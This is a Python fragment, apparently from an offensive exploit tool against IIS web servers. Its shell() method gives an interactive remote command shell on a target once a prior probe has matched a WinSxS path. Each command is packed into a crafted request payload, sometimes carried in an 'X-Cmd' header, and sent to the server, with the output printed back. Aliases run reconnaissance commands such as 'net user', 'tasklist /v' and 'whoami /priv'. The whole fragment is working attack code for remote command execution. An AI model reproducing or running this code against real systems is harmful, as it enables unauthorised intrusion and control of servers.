    def shell(self):
        if not self.matched_winsxs:
            print(f"  {C.ERR} Probe first")
            return

        W = 60
        target, user = self.host[:48], (self.identity.split()[0] if self.identity else '?')[:48]
        print()
        print(c(f"  ╔{'═' * W}╗", C.M))
        print(box_line("  SHELL", W, C.M + C.BOLD))
        print(c(f"  ╠{'═' * W}╣", C.M))
        print(box_line(f"  Target: {target}", W, C.M))
        print(box_line(f"  User:   {user}", W, C.M))
        print(c(f"  ╠{'═' * W}╣", C.M))
        print(box_line("  Type 'exit' to quit, 'help' for commands", W, C.M))
        print(c(f"  ╚{'═' * W}╝", C.M))
        print()

        aliases = {'sysinfo': 'systeminfo', 'users': 'net user', 'ps': 'tasklist /v', 'netstat': 'netstat -ano', 'privs': 'whoami /priv'}
        while True:
            try:
                cmd = input(c("iis", C.M) + c("@", C.D) + c(self.host, C.C) + c("> ", C.W)).strip()
            except (EOFError, KeyboardInterrupt):
                print()
                break
            if not cmd: continue
            if cmd.lower() in ('exit', 'quit', 'q'): break
            if cmd.lower() == 'help':
                print(f"    {c('Aliases:', C.D)} exec <command>, sysinfo, users, ps, netstat, privs")
                continue

            raw_cmd = cmd.strip()
            if raw_cmd.lower().startswith("exec "):
                inner = raw_cmd[5:].strip()
                if not inner:
                    print(c("    Usage: exec <command>", C.D))
                    continue
                cmd = f"cmd /c {inner}"
            else:
                cmd = aliases.get(raw_cmd.lower(), raw_cmd)
                
            cmd = aliases.get(cmd.lower(), cmd)
            use_header = '/' in cmd or len(cmd) > 100
            path = build_payload_body(cmd, self.matched_winsxs, "".join(random.choices(string.ascii_letters, k=6)), use_header, self.matched_style)
            extra = [f"X-Cmd: {cmd}"] if use_header else []

            try:
                resp = send(self.host, self.port, path, self.args.proxy, extra_headers=extra, scheme=self.scheme, host_header=self.host_header, timeout=self.args.timeout)
                body = dechunk(resp)
                if body.strip():
                    for line in body.strip().split('\n'): print(f"    {line}")
                else: print(c("    (no output)", C.D))
            except Exception as e:
                print(c(f"    Error: {e}", C.R))
            print()
